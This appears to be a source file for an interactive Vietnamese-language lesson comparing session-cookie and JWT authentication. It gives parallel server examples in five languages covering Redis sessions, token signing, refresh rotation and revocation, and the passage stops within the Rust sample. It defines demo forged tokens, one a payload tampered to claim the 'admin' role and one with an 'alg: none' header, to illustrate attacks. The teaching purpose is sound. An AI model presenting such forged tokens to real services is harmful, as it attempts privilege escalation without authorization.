import type { CSSProperties } from 'react';
import type { CodeFile, Lesson, Tone, ViewProps } from '../engine/types';
import { recorder, log } from '../engine/recorder';
import { Box, Html, Mover, Stage, Wire } from '../viz/primitives';

/* ---------------- Mô hình ---------------- */

type Mech = 'session' | 'jwt';
type Scenario = 'normal' | 'logout' | 'xss';
type Storage = 'memory' | 'local';
type Lane = 'B' | 'A' | 'D' | 'X';

interface Msg {
  id: string;
  from: Lane;
  to: Lane;
  text: string;
  tone: Tone;
}
interface Line {
  t: string;
  tone?: Tone;
}
interface JarRow {
  where: string;
  name: string;
  value: string;
  js: boolean;
  hot?: boolean;
}
interface StoreRow {
  k: string;
  v: string;
  t: string;
  tone?: Tone;
}
interface Check {
  t: string;
  ok: boolean;
}
interface S {
  msgs: Msg[];
  jar: JarRow[];
  mid: { title: string; tone: Tone; lines: Line[] } | null;
  store: StoreRow[];
  checks: Check[];
  clock: string;
  verdict: { text: string; tone: Tone } | null;
  xOn: boolean;
}

/* Hằng số: JWT thật, ký HS256 với một secret demo */
const SID = 'mrWVNh8uc8BLqY3GJqf90tUJ53DiSaptFvEZ3sAlwi8';
const SID_S = 'mrWV…';
const JWT_H = 'eyJhbGciOiJIUzI1NiIsInR5cCI6IkpXVCJ9';
const T1_P = 'eyJzdWIiOiI3Iiwicm9sZSI6InVzZXIiLCJqdGkiOiJhMWYzIiwiaWF0IjoxNzk1OTIxMjAwLCJleHAiOjE3OTU5MjIxMDB9';
const T1_S = 'IJq4MmJH6Gi7QmnxLhtULuY72dbLoGCz9GmmWd3BREA';
const T2_P = 'eyJzdWIiOiI3Iiwicm9sZSI6InVzZXIiLCJqdGkiOiJiN2MyIiwiaWF0IjoxNzk1OTIyMTYwLCJleHAiOjE3OTU5MjMwNjB9';
const T2_S = 'FN_VCn6CsGdcfbpFGLchTEDAcTLcCMTyI3SQzFgKAug';
const FORGED_P = 'eyJzdWIiOiI3Iiwicm9sZSI6ImFkbWluIiwianRpIjoiYTFmMyIsImlhdCI6MTc5NTkyMTIwMCwiZXhwIjoxNzk1OTIyMTAwfQ';
const ADMIN_SIG = 'i_s08pL2sopOBu1d5DGbFSG1S3-L3SfQIChgTuMuSj4';
const NONE_H = 'eyJhbGciOiJub25lIiwidHlwIjoiSldUIn0';
const NONE_P = 'eyJzdWIiOiI3Iiwicm9sZSI6ImFkbWluIn0';
const cut = (s: string, n = 44) => (s.length > n ? s.slice(0, n - 1) + '…' : s);

const SESSION: CodeFile['variants'] = {
  go: {
    file: 'session.go',
    source: `// session.go: cookie chỉ chứa session id, phiên nằm ở Redis (chi + go-redis + bcrypt)
app.Post("/login", func(w http.ResponseWriter, r *http.Request) { «loginroute»
	u, err := users.FindByEmail(r.Context(), r.FormValue("email")) «login»
	if err != nil || bcrypt.CompareHashAndPassword(u.Hash, []byte(r.FormValue("password"))) != nil { «login»
		writeJSON(w, 401, M{"error": "invalid_credentials"}) // cùng 1 lỗi «login»
		return
	}
	b := make([]byte, 32)
	rand.Read(b)                                   // crypto/rand «sid»
	sid := base64.RawURLEncoding.EncodeToString(b) // 256 bit ngẫu nhiên «sid»
	sess, _ := json.Marshal(Session{UserID: u.ID})
	rdb.Set(r.Context(), "sess:"+sid, sess, 30*time.Minute) «store»
	rdb.SAdd(r.Context(), fmt.Sprintf("user:%d:sessions", u.ID), sid) // để "đăng xuất mọi nơi" «index»
	http.SetCookie(w, &http.Cookie{Name: "sid", Value: sid, HttpOnly: true, Secure: true, «cookie»
		SameSite: http.SameSiteLaxMode, MaxAge: 1800}) «cookie»
	writeJSON(w, 200, M{"ok": true})
})

func requireSession(next http.Handler) http.Handler {
	return http.HandlerFunc(func(w http.ResponseWriter, r *http.Request) {
		key := "sess:" + cookie(r, "sid")
		raw, err := rdb.Get(r.Context(), key).Bytes() // 1 lần hỏi Redis / request «get»
		if err != nil { // redis.Nil: không có hoặc đã hết hạn «miss»
			writeJSON(w, 401, M{"error": "session_expired"}) «miss»
			return
		}
		rdb.Expire(r.Context(), key, 30*time.Minute) // sliding: còn dùng thì gia hạn «slide»
		var s Session
		json.Unmarshal(raw, &s) «user»
		next.ServeHTTP(w, r.WithContext(context.WithValue(r.Context(), userKey, s))) «user»
	})
}

app.With(requireSession).Get("/me", func(w http.ResponseWriter, r *http.Request) { «me»
	writeJSON(w, 200, M{"id": userOf(r).UserID}) «me»
})

app.With(requireSession).Post("/logout", func(w http.ResponseWriter, r *http.Request) {
	rdb.Del(r.Context(), "sess:"+cookie(r, "sid")) // thu hồi NGAY LẬP TỨC «del»
	http.SetCookie(w, &http.Cookie{Name: "sid", MaxAge: -1}) «clear»
	w.WriteHeader(http.StatusNoContent)
})

app.With(requireSession).Post("/logout-all", func(w http.ResponseWriter, r *http.Request) { «all»
	sids := rdb.SMembers(r.Context(), fmt.Sprintf("user:%d:sessions", userOf(r).UserID)).Val() «all»
	for _, s := range sids {
		rdb.Del(r.Context(), "sess:"+s) // mọi thiết bị «all»
	}
	w.WriteHeader(http.StatusNoContent)
})
`,
  },
  node: {
    file: 'session.ts',
    source: `// session.ts: cookie chỉ chứa session id, phiên nằm ở Redis (Express + ioredis + bcrypt)
app.post("/login", async (req, res) => { «loginroute»
  const user = await db.findUserByEmail(req.body.email); «login»
  if (!user || !(await bcrypt.compare(req.body.password, user.hash))) «login»
    return res.status(401).json({ error: "invalid_credentials" }); // cùng 1 lỗi «login»
  const sid = crypto.randomBytes(32).toString("base64url");     // 256 bit ngẫu nhiên «sid»
  await redis.set(\`sess:\${sid}\`, JSON.stringify({ userId: user.id }), "EX", 1800); «store»
  await redis.sadd(\`user:\${user.id}:sessions\`, sid);           // để "đăng xuất mọi nơi" «index»
  res.cookie("sid", sid, { httpOnly: true, secure: true, sameSite: "lax", maxAge: 1800e3 }); «cookie»
  res.json({ ok: true });
});

async function requireSession(req: Request, res: Response, next: NextFunction) {
  const raw = await redis.get(\`sess:\${req.cookies.sid}\`);   // 1 lần hỏi Redis / request «get»
  if (!raw) return res.status(401).json({ error: "session_expired" }); «miss»
  await redis.expire(\`sess:\${req.cookies.sid}\`, 1800);        // sliding: còn dùng thì gia hạn «slide»
  req.user = JSON.parse(raw); «user»
  next();
}

app.get("/me", requireSession, (req, res) => res.json({ id: req.user.userId })); «me»

app.post("/logout", requireSession, async (req, res) => {
  await redis.del(\`sess:\${req.cookies.sid}\`);                  // thu hồi NGAY LẬP TỨC «del»
  res.clearCookie("sid").status(204).end(); «clear»
});

app.post("/logout-all", requireSession, async (req, res) => { «all»
  const sids = await redis.smembers(\`user:\${req.user.userId}:sessions\`); «all»
  await redis.del(...sids.map((s) => \`sess:\${s}\`));              // mọi thiết bị «all»
  res.status(204).end();
});
`,
  },
  java: {
    file: 'SessionAuth.java',
    source: `// SessionAuth.java: cookie chỉ chứa session id, phiên nằm ở Redis (Spring Boot + StringRedisTemplate)
@PostMapping("/login") «loginroute»
ResponseEntity<?> login(@RequestBody LoginReq in, HttpServletResponse res) throws Exception {
  var user = users.findByEmail(in.email()).orElse(null); «login»
  if (user == null || !bcrypt.matches(in.password(), user.hash())) «login»
    return ResponseEntity.status(401).body(Map.of("error", "invalid_credentials")); // cùng 1 lỗi «login»
  byte[] b = new byte[32]; secureRandom.nextBytes(b);                    // SecureRandom «sid»
  String sid = Base64.getUrlEncoder().withoutPadding().encodeToString(b); // 256 bit ngẫu nhiên «sid»
  redis.opsForValue().set("sess:" + sid, json.writeValueAsString(new Sess(user.id())), Duration.ofMinutes(30)); «store»
  redis.opsForSet().add("user:" + user.id() + ":sessions", sid);          // để "đăng xuất mọi nơi" «index»
  res.addHeader(SET_COOKIE, ResponseCookie.from("sid", sid).httpOnly(true).secure(true) «cookie»
      .sameSite("Lax").maxAge(Duration.ofMinutes(30)).build().toString()); «cookie»
  return ResponseEntity.ok(Map.of("ok", true));
}

// SessionInterceptor (HandlerInterceptor) chạy trước các API cần đăng nhập
public boolean preHandle(HttpServletRequest req, HttpServletResponse res, Object h) throws Exception {
  String key = "sess:" + cookie(req, "sid");
  String raw = redis.opsForValue().get(key);                 // 1 lần hỏi Redis / request «get»
  if (raw == null) { res.sendError(401, "session_expired"); return false; } «miss»
  redis.expire(key, Duration.ofMinutes(30));                 // sliding: còn dùng thì gia hạn «slide»
  req.setAttribute("user", json.readValue(raw, Sess.class)); «user»
  return true;
}

@GetMapping("/me") «me»
Map<String, Long> me(@RequestAttribute("user") Sess u) { return Map.of("id", u.userId()); } «me»

@PostMapping("/logout")
ResponseEntity<Void> logout(@CookieValue("sid") String sid) {
  redis.delete("sess:" + sid);                               // thu hồi NGAY LẬP TỨC «del»
  return ResponseEntity.noContent().header(SET_COOKIE, ResponseCookie.from("sid", "").maxAge(0).build().toString()).build(); «clear»
}

@PostMapping("/logout-all") «all»
ResponseEntity<Void> logoutAll(@RequestAttribute("user") Sess u) {
  var sids = redis.opsForSet().members("user:" + u.userId() + ":sessions"); «all»
  redis.delete(sids.stream().map(s -> "sess:" + s).toList()); // mọi thiết bị «all»
  return ResponseEntity.noContent().build();
}
`,
  },
  csharp: {
    file: 'Session.cs',
    source: `// Session.cs: cookie chỉ chứa session id, phiên nằm ở Redis (ASP.NET Core + StackExchange.Redis + BCrypt.Net)
var redis = app.Services.GetRequiredService<IConnectionMultiplexer>().GetDatabase();

app.MapPost("/login", async (LoginReq req, HttpResponse res, UserRepo users) => «loginroute»
{
    var user = await users.FindByEmail(req.Email); «login»
    if (user is null || !BCrypt.Net.BCrypt.Verify(req.Password, user.Hash)) «login»
        return Results.Json(new { error = "invalid_credentials" }, statusCode: 401); // cùng 1 lỗi «login»
    var sid = Base64Url.EncodeToString(RandomNumberGenerator.GetBytes(32)); // 256 bit ngẫu nhiên «sid»
    await redis.StringSetAsync($"sess:{sid}", JsonSerializer.Serialize(new Sess(user.Id)), TimeSpan.FromMinutes(30)); «store»
    await redis.SetAddAsync($"user:{user.Id}:sessions", sid);     // để "đăng xuất mọi nơi" «index»
    res.Cookies.Append("sid", sid, new() { HttpOnly = true, Secure = true, «cookie»
        SameSite = SameSiteMode.Lax, MaxAge = TimeSpan.FromMinutes(30) }); «cookie»
    return Results.Ok(new { ok = true });
});

var authed = app.MapGroup("/").AddEndpointFilter(async (ctx, next) => // requireSession
{
    var http = ctx.HttpContext;
    var key = $"sess:{http.Request.Cookies["sid"]}";
    var raw = await redis.StringGetAsync(key);                    // 1 lần hỏi Redis / request «get»
    if (raw.IsNull) return Results.Json(new { error = "session_expired" }, statusCode: 401); «miss»
    await redis.KeyExpireAsync(key, TimeSpan.FromMinutes(30));    // sliding: còn dùng thì gia hạn «slide»
    http.Items["user"] = JsonSerializer.Deserialize<Sess>(raw.ToString()); «user»
    return await next(ctx);
});

authed.MapGet("/me", (HttpContext h) => new { id = ((Sess)h.Items["user"]!).UserId }); «me»

authed.MapPost("/logout", async (HttpContext h) =>
{
    await redis.KeyDeleteAsync($"sess:{h.Request.Cookies["sid"]}"); // thu hồi NGAY LẬP TỨC «del»
    h.Response.Cookies.Delete("sid"); «clear»
    return Results.NoContent();
});

authed.MapPost("/logout-all", async (HttpContext h) => «all»
{
    var sids = await redis.SetMembersAsync($"user:{((Sess)h.Items["user"]!).UserId}:sessions"); «all»
    await redis.KeyDeleteAsync(sids.Select(s => (RedisKey)$"sess:{s}").ToArray()); // mọi thiết bị «all»
    return Results.NoContent();
});
`,
  },
  rust: {
    file: 'session.rs',
    source: `// session.rs: cookie chỉ chứa session id, phiên nằm ở Redis (axum + axum-extra + redis + bcrypt)
async fn login(State(app): State<App>, jar: CookieJar, Json(req): Json<LoginReq>) -> ApiResult<(CookieJar, Json<Value>)> { «loginroute»
    let user = app.users.find_by_email(&req.email).await?; «login»
    let Some(user) = user.filter(|u| bcrypt::verify(&req.password, &u.hash).unwrap_or(false)) else { «login»
        return Err(ApiError::unauthorized("invalid_credentials")); // cùng 1 lỗi «login»
    };
    let sid = URL_SAFE_NO_PAD.encode(rand::random::<[u8; 32]>());  // 256 bit ngẫu nhiên «sid»
    let mut r = app.redis.clone();
    let _: () = r.set_ex(format!("sess:{sid}"), json!({ "userId": user.id }).to_string(), 1800).await?; «store»
    let _: () = r.sadd(format!("user:{}:sessions", user.id), &sid).await?; // để "đăng xuất mọi nơi" «index»
    let c = Cookie::build(("sid", sid)).http_only(true).secure(true) «cookie»
        .same_site(SameSite::Lax).max_age(Duration::minutes(30)); «cookie»
    Ok((jar.add(c), Json(json!({ "ok": true }))))
}

async fn require_session(State(app): State<App>, jar: CookieJar, mut req: Request, next: Next) -> ApiResult<Response> {
    let key = format!("sess:{}", jar.get("sid").map(|c| c.value()).unwrap_or_default());
    let mut r = app.redis.clone();
    let raw: Option<String> = r.get(&key).await?;                 // 1 lần hỏi Redis / request «get»
    let raw = raw.ok_or(ApiError::unauthorized("session_expired"))?; «miss»
    let _: () = r.expire(&key, 1800).await?;                       // sliding: còn dùng thì gia hạn «slide»
    req.extensions_mut().insert(serde_json::from_str::<Sess>(&raw)?); «user»
    Ok(next.run(req).await)
}

async fn me(Extension(u): Extension<Sess>) -> Json<Value> { Json(json!({ "id": u.user_id })) } «me»

async fn logout(State(app): State<App>, jar: CookieJar) -> ApiResult<(CookieJar, StatusCode)> {
    let sid = jar.get("sid").map(|c| c.value().to_owned()).unwrap_or_default();
    let _: () = app.redis.clone().del(format!("sess:{sid}")).await?; // thu hồi NGAY LẬP TỨC «del»
    Ok((jar.remove(Cookie::from("sid")), StatusCode::NO_CONTENT)) «clear»
}

async fn logout_all(State(app): State<App>, Extension(u): Extension<Sess>) -> ApiResult<StatusCode> { «all»
    let mut r = app.redis.clone();
    let sids: Vec<String> = r.smembers(format!("user:{}:sessions", u.user_id)).await?; «all»
    let _: () = r.del(sids.iter().map(|s| format!("sess:{s}")).collect::<Vec<_>>()).await?; // mọi thiết bị «all»
    Ok(StatusCode::NO_CONTENT)
}
`,
  },
};

const JWT: CodeFile['variants'] = {
  go: {
    file: 'jwt.go',
    source: `// jwt.go: access token tự chứa (JWT) + refresh token xoay vòng (chi + golang-jwt/v5)
var secret = []byte(os.Getenv("JWT_SECRET")) // chỉ server biết

app.Post("/login", func(w http.ResponseWriter, r *http.Request) { «loginroute»
	u, err := verifyPassword(r.Context(), r.FormValue("email"), r.FormValue("password")) // bcrypt «verifypw»
	if err != nil {
		writeJSON(w, 401, M{"error": "invalid_credentials"})
		return
	}
	access, _ := signAccess(u.ID, u.Role)              // KHÔNG lưu ở server «sign»
	refresh := issueRefresh(r.Context(), u.ID, newFamilyID()) // DB chỉ lưu HASH «issue»
	http.SetCookie(w, &http.Cookie{Name: "rt", Value: refresh, Path: "/auth", «rtcookie»
		HttpOnly: true, Secure: true, SameSite: http.SameSiteStrictMode}) «rtcookie»
	writeJSON(w, 200, M{"access_token": access, "expires_in": 900}) «resp»
	// (nếu frontend tự giữ: trả thêm "refresh_token": refresh trong JSON) «local»
})

func signAccess(uid int64, role string) (string, error) {
	return jwt.NewWithClaims(jwt.SigningMethodHS256, Claims{Role: role, RegisteredClaims: jwt.RegisteredClaims{ «sign»
		Subject: strconv.FormatInt(uid, 10), ID: randomID(), «sign»
		ExpiresAt: jwt.NewNumericDate(time.Now().Add(15 * time.Minute))}}).SignedString(secret) «sign»
}

func requireJWT(next http.Handler) http.Handler {
	return http.HandlerFunc(func(w http.ResponseWriter, r *http.Request) {
		raw := strings.TrimPrefix(r.Header.Get("Authorization"), "Bearer ")
		var c Claims
		_, err := jwt.ParseWithClaims(raw, &c, func(*jwt.Token) (any, error) { return secret, nil }, «verify»
			jwt.WithValidMethods([]string{"HS256"})) // chữ ký + exp «verify»
		if err != nil { «catch»
			code := "invalid_token" «catch»
			if errors.Is(err, jwt.ErrTokenExpired) { «catch»
				code = "token_expired" «catch»
			}
			writeJSON(w, 401, M{"error": code}) «catch»
			return
		}
		if rdb.Exists(r.Context(), "deny:"+c.ID).Val() == 1 { // chỉ cần nếu muốn thu hồi sớm «denycheck»
			writeJSON(w, 401, M{"error": "token_revoked"}) «denycheck»
			return
		}
		next.ServeHTTP(w, r.WithContext(context.WithValue(r.Context(), claimsKey, c)))
	})
}

app.With(requireJWT).Get("/me", func(w http.ResponseWriter, r *http.Request) { «me»
	c := claimsOf(r)
	writeJSON(w, 200, M{"id": c.Subject, "role": c.Role}) «me»
})

app.Post("/auth/refresh", func(w http.ResponseWriter, r *http.Request) {
	old, err := store.FindRefresh(r.Context(), sha256hex(cookie(r, "rt"))) // JOIN users lấy role «find»
	if err != nil || old.RevokedAt != nil { «revoked»
		writeJSON(w, 401, M{"error": "invalid_refresh"}) «revoked»
		return
	}
	if old.UsedAt != nil { // token ĐÃ DÙNG mà còn bị gửi lại «reuse»
		store.RevokeFamily(r.Context(), old.FamilyID) // → bị đánh cắp: huỷ cả họ «reuse»
		writeJSON(w, 401, M{"error": "refresh_reuse_detected"}) «reuse»
		return
	}
	store.MarkUsed(r.Context(), old.ID) «used»
	refresh := issueRefresh(r.Context(), old.UserID, old.FamilyID) // xoay vòng: token MỚI «rotate»
	http.SetCookie(w, &http.Cookie{Name: "rt", Value: refresh, Path: "/auth", HttpOnly: true, Secure: true, SameSite: http.SameSiteStrictMode})
	access, _ := signAccess(old.UserID, old.Role) «newaccess»
	writeJSON(w, 200, M{"access_token": access, "expires_in": 900}) «newaccess»
})

app.With(requireJWT).Post("/auth/logout", func(w http.ResponseWriter, r *http.Request) {
	store.RevokeFamilyOf(r.Context(), sha256hex(cookie(r, "rt"))) // refresh token chết ngay «logoutrt»
	c := claimsOf(r)
	rdb.Set(r.Context(), "deny:"+c.ID, 1, time.Until(c.ExpiresAt.Time)) // access: chặn tới lúc hết hạn «deny»
	http.SetCookie(w, &http.Cookie{Name: "rt", Path: "/auth", MaxAge: -1})
	w.WriteHeader(http.StatusNoContent)
})
`,
  },
  node: {
    file: 'jwt.ts',
    source: `// jwt.ts: access token tự chứa (JWT) + refresh token xoay vòng (Express + jose)
const SECRET = new TextEncoder().encode(process.env.JWT_SECRET); // chỉ server biết

app.post("/login", async (req, res) => { «loginroute»
  const user = await verifyPassword(req.body.email, req.body.password); // bcrypt, sai → 401 «verifypw»
  const access = await signAccess(user.id, user.role);              // KHÔNG lưu ở server «sign»
  const refresh = await issueRefresh(user.id, newFamilyId());       // DB chỉ lưu HASH «issue»
  res.cookie("rt", refresh, { httpOnly: true, secure: true, sameSite: "strict", path: "/auth" }); «rtcookie»
  res.json({ access_token: access, expires_in: 900 }); «resp»
  // (nếu frontend tự giữ: res.json({ access_token: access, refresh_token: refresh })) «local»
});

const signAccess = (uid: number, role: string) => new SignJWT({ role }) «sign»
  .setProtectedHeader({ alg: "HS256" }).setSubject(String(uid)) «sign»
  .setJti(randomId()).setExpirationTime("15m").sign(SECRET); «sign»

async function requireJwt(req: Request, res: Response, next: NextFunction) {
  const token = req.headers.authorization?.replace("Bearer ", "") ?? "";
  try {
    req.user = (await jwtVerify(token, SECRET, { algorithms: ["HS256"] })).payload; // chữ ký + exp «verify»
  } catch (e) { «catch»
    return res.status(401).json({ error: e instanceof errors.JWTExpired ? "token_expired" : "invalid_token" }); «catch»
  }
  if (await redis.exists(\`deny:\${req.user.jti}\`))     // chỉ cần nếu muốn thu hồi sớm «denycheck»
    return res.status(401).json({ error: "token_revoked" }); «denycheck»
  next();
}

app.get("/me", requireJwt, (req, res) => res.json({ id: req.user.sub, role: req.user.role })); «me»

app.post("/auth/refresh", async (req, res) => {
  const old = await db.findRefresh(sha256(req.cookies.rt ?? req.body.refresh_token)); // JOIN users lấy role «find»
  if (!old || old.revokedAt) return res.status(401).json({ error: "invalid_refresh" }); «revoked»
  if (old.usedAt) {                                    // token ĐÃ DÙNG mà còn bị gửi lại «reuse»
    await db.revokeFamily(old.familyId);              // → bị đánh cắp: huỷ cả họ «reuse»
    return res.status(401).json({ error: "refresh_reuse_detected" }); «reuse»
  }
  await db.markUsed(old.id); «used»
  const refresh = await issueRefresh(old.userId, old.familyId); // xoay vòng: token MỚI «rotate»
  res.cookie("rt", refresh, { httpOnly: true, secure: true, sameSite: "strict", path: "/auth" });
  res.json({ access_token: await signAccess(old.userId, old.role), expires_in: 900 }); «newaccess»
});

app.post("/auth/logout", requireJwt, async (req, res) => {
  await db.revokeFamilyOf(sha256(req.cookies.rt));     // refresh token chết ngay «logoutrt»
  await redis.set(\`deny:\${req.user.jti}\`, 1, "EXAT", req.user.exp); // access: chặn tới lúc hết hạn «deny»
  res.clearCookie("rt", { path: "/auth" }).status(204).end();
});
`,
  },
  java: {
    file: 'JwtAuth.java',
    source: `// JwtAuth.java: access token tự chứa (JWT) + refresh token xoay vòng (Spring Security JwtEncoder/JwtDecoder)
@PostMapping("/login") «loginroute»
ResponseEntity<?> login(@RequestBody LoginReq in) {
  User user = auth.verifyPassword(in.email(), in.password());           // bcrypt, sai → 401 «verifypw»
  String access = signAccess(user.id(), user.role());                   // KHÔNG lưu ở server «sign»
  String refresh = refreshTokens.issue(user.id(), UUID.randomUUID());  // DB chỉ lưu HASH «issue»
  return ResponseEntity.ok().header(SET_COOKIE, rtCookie(refresh))     // HttpOnly, Secure, SameSite=Strict, Path=/auth «rtcookie»
      .body(Map.of("access_token", access, "expires_in", 900)); «resp»
  // (nếu frontend tự giữ: body thêm "refresh_token", refresh) «local»
}

String signAccess(long uid, String role) {
  var claims = JwtClaimsSet.builder().subject(String.valueOf(uid)).claim("role", role) «sign»
      .id(randomId()).expiresAt(Instant.now().plus(15, ChronoUnit.MINUTES)).build(); «sign»
  return encoder.encode(JwtEncoderParameters.from(JwsHeader.with(MacAlgorithm.HS256).build(), claims)).getTokenValue(); «sign»
}

// JwtFilter (OncePerRequestFilter) chạy trước các API cần đăng nhập
protected void doFilterInternal(HttpServletRequest req, HttpServletResponse res, FilterChain chain) throws ServletException, IOException {
  String token = String.valueOf(req.getHeader("Authorization")).replace("Bearer ", "");
  Jwt jwt;
  try {
    jwt = decoder.decode(token); // NimbusJwtDecoder, chỉ HS256: chữ ký + exp «verify»
  } catch (JwtValidationException e) { // hết hạn (exp) «catch»
    res.sendError(401, "token_expired"); return; «catch»
  } catch (JwtException e) {           // sai chữ ký, sai alg, hỏng định dạng «catch»
    res.sendError(401, "invalid_token"); return; «catch»
  }
  if (Boolean.TRUE.equals(redis.hasKey("deny:" + jwt.getId()))) { // chỉ cần nếu muốn thu hồi sớm «denycheck»
    res.sendError(401, "token_revoked"); return; «denycheck»
  }
  req.setAttribute("jwt", jwt);
  chain.doFilter(req, res);
}

@GetMapping("/me") «me»
Map<String, String> me(@RequestAttribute Jwt jwt) { return Map.of("id", jwt.getSubject(), "role", jwt.getClaimAsString("role")); } «me»

@PostMapping("/auth/refresh")
ResponseEntity<?> refresh(@CookieValue(name = "rt", required = false) String rt) {
  var old = refreshTokens.findByHash(sha256(rt)).orElse(null);          // JOIN users lấy role «find»
  if (old == null || old.revokedAt() != null) return ResponseEntity.status(401).body(Map.of("error", "invalid_refresh")); «revoked»
  if (old.usedAt() != null) {                         // token ĐÃ DÙNG mà còn bị gửi lại «reuse»
    refreshTokens.revokeFamily(old.familyId());       // → bị đánh cắp: huỷ cả họ «reuse»
    return ResponseEntity.status(401).body(Map.of("error", "refresh_reuse_detected")); «reuse»
  }
  refreshTokens.markUsed(old.id()); «used»
  String next = refreshTokens.issue(old.userId(), old.familyId()); // xoay vòng: token MỚI «rotate»
  return ResponseEntity.ok().header(SET_COOKIE, rtCookie(next))
      .body(Map.of("access_token", signAccess(old.userId(), old.role()), "expires_in", 900)); «newaccess»
}

@PostMapping("/auth/logout")
ResponseEntity<Void> logout(@CookieValue("rt") String rt, @RequestAttribute Jwt jwt) {
  refreshTokens.revokeFamilyOf(sha256(rt));            // refresh token chết ngay «logoutrt»
  redis.opsForValue().set("deny:" + jwt.getId(), "1", Duration.between(Instant.now(), jwt.getExpiresAt())); // chặn tới lúc hết hạn «deny»
  return ResponseEntity.noContent().header(SET_COOKIE, clearRtCookie()).build();
}
`,
  },
  csharp: {
    file: 'Jwt.cs',
    source: `// Jwt.cs: access token tự chứa (JWT) + refresh token xoay vòng (ASP.NET Core + JwtBearer)
var key = new SymmetricSecurityKey(Encoding.UTF8.GetBytes(builder.Configuration["JWT_SECRET"]!)); // chỉ server biết
builder.Services.AddAuthentication().AddJwtBearer(o =>
{
    o.MapInboundClaims = false;
    o.TokenValidationParameters = new() { IssuerSigningKey = key, ValidAlgorithms = ["HS256"], «verify»
        ValidateIssuer = false, ValidateAudience = false, ClockSkew = TimeSpan.Zero }; // chữ ký + exp «verify»
    o.Events = new()
    {
        OnAuthenticationFailed = c => // → 401, WWW-Authenticate: Bearer error="invalid_token" «catch»
        {
            c.Response.Headers["X-Auth-Error"] = c.Exception is SecurityTokenExpiredException ? "token_expired" : "invalid_token"; «catch»
            return Task.CompletedTask;
        },
        OnTokenValidated = async c => // chỉ cần nếu muốn thu hồi sớm
        {
            var redis = c.HttpContext.RequestServices.GetRequiredService<IDatabase>();
            if (await redis.KeyExistsAsync($"deny:{c.Principal!.FindFirstValue("jti")}")) «denycheck»
                c.Fail("token_revoked"); «denycheck»
        },
    };
});

app.MapPost("/login", async (LoginReq req, HttpResponse res, AuthService auth, RefreshStore rts) => «loginroute»
{
    var user = await auth.VerifyPassword(req.Email, req.Password);  // bcrypt, sai → 401 «verifypw»
    var access = SignAccess(user.Id, user.Role);                    // KHÔNG lưu ở server «sign»
    var refresh = await rts.Issue(user.Id, Guid.NewGuid());         // DB chỉ lưu HASH «issue»
    res.Cookies.Append("rt", refresh, new() { HttpOnly = true, Secure = true, SameSite = SameSiteMode.Strict, Path = "/auth" }); «rtcookie»
    return Results.Ok(new { access_token = access, expires_in = 900 }); «resp»
    // (nếu frontend tự giữ: trả thêm refresh_token = refresh) «local»
});

string SignAccess(long uid, string role) => new JsonWebTokenHandler().CreateToken(new SecurityTokenDescriptor «sign»
{
    Claims = new Dictionary<string, object> { ["sub"] = uid.ToString(), ["role"] = role, ["jti"] = RandomId() }, «sign»
    Expires = DateTime.UtcNow.AddMinutes(15), SigningCredentials = new(key, SecurityAlgorithms.HmacSha256), «sign»
});

app.MapGet("/me", (ClaimsPrincipal u) => new { id = u.FindFirstValue("sub"), role = u.FindFirstValue("role") }).RequireAuthorization(); «me»

app.MapPost("/auth/refresh", async (HttpRequest req, HttpResponse res, RefreshStore rts) =>
{
    var old = await rts.FindByHash(Sha256(req.Cookies["rt"]));     // JOIN users lấy role «find»
    if (old is null || old.RevokedAt is not null) return Results.Json(new { error = "invalid_refresh" }, statusCode: 401); «revoked»
    if (old.UsedAt is not null)                                     // token ĐÃ DÙNG mà còn bị gửi lại «reuse»
    {
        await rts.RevokeFamily(old.FamilyId);                       // → bị đánh cắp: huỷ cả họ «reuse»
        return Results.Json(new { error = "refresh_reuse_detected" }, statusCode: 401); «reuse»
    }
    await rts.MarkUsed(old.Id); «used»
    var next = await rts.Issue(old.UserId, old.FamilyId);           // xoay vòng: token MỚI «rotate»
    res.Cookies.Append("rt", next, new() { HttpOnly = true, Secure = true, SameSite = SameSiteMode.Strict, Path = "/auth" });
    return Results.Ok(new { access_token = SignAccess(old.UserId, old.Role), expires_in = 900 }); «newaccess»
});

app.MapPost("/auth/logout", async (HttpContext h, ClaimsPrincipal u, RefreshStore rts, IDatabase redis) =>
{
    await rts.RevokeFamilyOf(Sha256(h.Request.Cookies["rt"]));     // refresh token chết ngay «logoutrt»
    var exp = DateTimeOffset.FromUnixTimeSeconds(long.Parse(u.FindFirstValue("exp")!));
    await redis.StringSetAsync($"deny:{u.FindFirstValue("jti")}", 1, exp - DateTimeOffset.UtcNow); // chặn tới lúc hết hạn «deny»
    h.Response.Cookies.Delete("rt", new() { Path = "/auth" });
    return Results.NoContent();
}).RequireAuthorization();
`,
  },
  rust: {
    file: 'jwt.rs',
    source: `// jwt.rs: access token tự chứa (JWT) + refresh token xoay vòng (axum + jsonwebtoken)
async fn login(State(app): State<App>, jar: CookieJar, Json(req): Json<LoginReq>) -> ApiResult<(CookieJar, Json<Value>)> { «loginroute»
    let user = app.auth.verify_password(&req.email, &req.password).await?; // bcrypt, sai → 401 «verifypw»
    let access = sign_access(&app, user.id, &user.role)?;                  // KHÔNG lưu ở server «sign»
    let refresh = app.refresh.issue(user.id, Uuid::new_v4()).await?;      // DB chỉ lưu HASH «issue»
    let jar = jar.add(rt_cookie(refresh));        // HttpOnly, Secure, SameSite=Strict, Path=/auth «rtcookie»
    Ok((jar, Json(json!({ "access_token": access, "expires_in": 900 })))) «resp»
    // (nếu frontend tự giữ: thêm "refresh_token": refresh vào JSON) «local»
}

fn sign_access(app: &App, uid: i64, role: &str) -> jsonwebtoken::errors::Result<String> {
    let claims = Claims { sub: uid.to_string(), role: role.into(), jti: random_id(), exp: now() + 15 * 60 }; «sign»
    encode(&Header::new(Algorithm::HS256), &claims, &app.enc_key) «sign»
}

async fn require_jwt(State(app): State<App>, mut req: Request, next: Next) -> ApiResult<Response> {
    let token = bearer(&req).unwrap_or_default();
    let claims = match decode::<Claims>(token, &app.dec_key, &Validation::new(Algorithm::HS256)) { // chữ ký + exp «verify»
        Ok(d) => d.claims, «verify»
        Err(e) if *e.kind() == ErrorKind::ExpiredSignature => return Err(ApiError::unauthorized("token_expired")), «catch»
        Err(_) => return Err(ApiError::unauthorized("invalid_token")), «catch»
    };
    let revoked: bool = app.redis.clone().exists(format!("deny:{}", claims.jti)).await?; // chỉ cần nếu muốn thu hồi sớm «denycheck»
    if revoked { return Err(ApiError::unauthorized("token_revoked")); } «denycheck»
    req.extensions_mut().insert(claims);
    Ok(next.run(req).await)
}

async fn me(Extension(c): Extension<Claims>) -> Json<Value> { Json(json!({ "id": c.sub, "role": c.role })) } «me»

